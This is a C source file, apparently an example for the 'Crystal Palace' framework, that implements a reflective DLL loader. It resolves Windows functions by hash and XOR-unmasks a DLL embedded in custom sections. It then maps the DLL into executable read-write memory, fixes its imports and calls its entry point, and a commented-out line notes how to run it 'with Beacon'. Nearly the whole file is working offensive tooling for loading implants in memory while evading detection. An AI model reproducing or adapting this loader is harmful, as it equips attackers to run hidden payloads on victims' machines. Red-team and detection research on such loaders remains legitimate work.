/*
 * Copyright 2025-2026 Adversary Fan Fiction Writers Guild
 *
 * Redistribution and use in source and binary forms, with or without modification, are
 * permitted provided that the following conditions are met:
 *
 * 1. Redistributions of source code must retain the above copyright notice, this list of
 * conditions and the following disclaimer.
 *
 * 2. Redistributions in binary form must reproduce the above copyright notice, this list of
 * conditions and the following disclaimer in the documentation and/or other materials provided
 * with the distribution.
 *
 * 3. Neither the name of the copyright holder nor the names of its contributors may be used to
 * endorse or promote products derived from this software without specific prior written
 * permission.
 *
 * THIS SOFTWARE IS PROVIDED BY THE COPYRIGHT HOLDERS AND CONTRIBUTORS Ã¢Â€ÂœAS ISÃ¢Â€Â AND ANY EXPRESS
 * OR IMPLIED WARRANTIES, INCLUDING, BUT NOT LIMITED TO, THE IMPLIED WARRANTIES OF
 * MERCHANTABILITY AND FITNESS FOR A PARTICULAR PURPOSE ARE DISCLAIMED. IN NO EVENT SHALL THE
 * COPYRIGHT HOLDER OR CONTRIBUTORS BE LIABLE FOR ANY DIRECT, INDIRECT, INCIDENTAL, SPECIAL,
 * EXEMPLARY, OR CONSEQUENTIAL DAMAGES (INCLUDING, BUT NOT LIMITED TO, PROCUREMENT OF
 * SUBSTITUTE GOODS OR SERVICES; LOSS OF USE, DATA, OR PROFITS; OR BUSINESS INTERRUPTION)
 * HOWEVER CAUSED AND ON ANY THEORY OF LIABILITY, WHETHER IN CONTRACT, STRICT LIABILITY, OR
 * TORT (INCLUDING NEGLIGENCE OR OTHERWISE) ARISING IN ANY WAY OUT OF THE USE OF THIS SOFTWARE,
 * EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGE.
 */
 
#include <windows.h>
#include "tcg.h"
 
WINBASEAPI LPVOID WINAPI KERNEL32$VirtualAlloc (LPVOID lpAddress, SIZE_T dwSize, DWORD flAllocationType, DWORD flProtect);
WINBASEAPI WINBOOL WINAPI KERNEL32$VirtualFree (LPVOID lpAddress, SIZE_T dwSize, DWORD dwFreeType);
 
/*
 * This is our opt-in Dynamic Function Resolution resolver. It turns MODULE$Function into pointers.
 * See dfr "resolve" in loader.spec
 */
FARPROC resolve(DWORD modHash, DWORD funcHash) {
    HANDLE hModule = findModuleByHash(modHash);
    return findFunctionByHash(hModule, funcHash);
}
 
/*
 * This is our opt-in function to help fix ptrs in x86 PIC. See fixptrs _caller" in loader.spec
 */
#ifdef WIN_X86
__declspec(noinline) ULONG_PTR caller( VOID ) { return (ULONG_PTR)WIN_GET_CALLER(); }
#endif
 
/*
 * This is the Crystal Palace convention for getting ahold of data linked with this loader.
 * (_RESOURCE is defined in tcg.h, it's just a struct with length/value fields)
 */
 
_RESOURCE g_dll  __attribute__((section("my_data")));
_RESOURCE g_key  __attribute__((section("my_key")));
 
/*
 * Our embedded resources are masked, so we need to unmask them.
 */
char * unmask(_RESOURCE * rsrc) {
    char      * dst;
 
    /* allocate memory for our unmasked content */
    dst = KERNEL32$VirtualAlloc( NULL, rsrc->length, MEM_RESERVE|MEM_COMMIT, PAGE_READWRITE );
    dprintf("ALLOC %p (%d bytes)", dst, rsrc->length);
 
    /* unmask it */
    for (int x = 0; x < rsrc->length; x++) {
        dst[x] = rsrc->value[x] ^ g_key.value[x % g_key.length];
    }
 
    return dst;
}
 
/*
 * Our reflective loader itself, have fun, go nuts!
 */
void go() {
    char       * dst;
    char       * src;
    DLLDATA      data;
    IMPORTFUNCS  funcs;
 
    /* unmask our DLL data */
    src = unmask(&g_dll);
 
    /* parse our DLL! */
    ParseDLL(src, &data);
 
    /* allocate memory for it! */
    dst = KERNEL32$VirtualAlloc( NULL, SizeOfDLL(&data), MEM_RESERVE|MEM_COMMIT, PAGE_EXECUTE_READWRITE );
 
    /* load the damned thing */
    LoadDLL(&data, src, dst);
 
    /* setup our IMPORTFUNCS data structure */
    funcs.GetProcAddress = GetProcAddress;
    funcs.LoadLibraryA   = LoadLibraryA;
 
    /* process the imports */
    ProcessImports(&funcs, &data, dst);
 
    /* pass execution to our DLL */
    EntryPoint(&data, dst)((HINSTANCE)dst, DLL_PROCESS_ATTACH, NULL);
    /* if you want to run with Beacon */
    //EntryPoint(&data, dst)((HINSTANCE) (char*)go, 0x4, NULL);
}
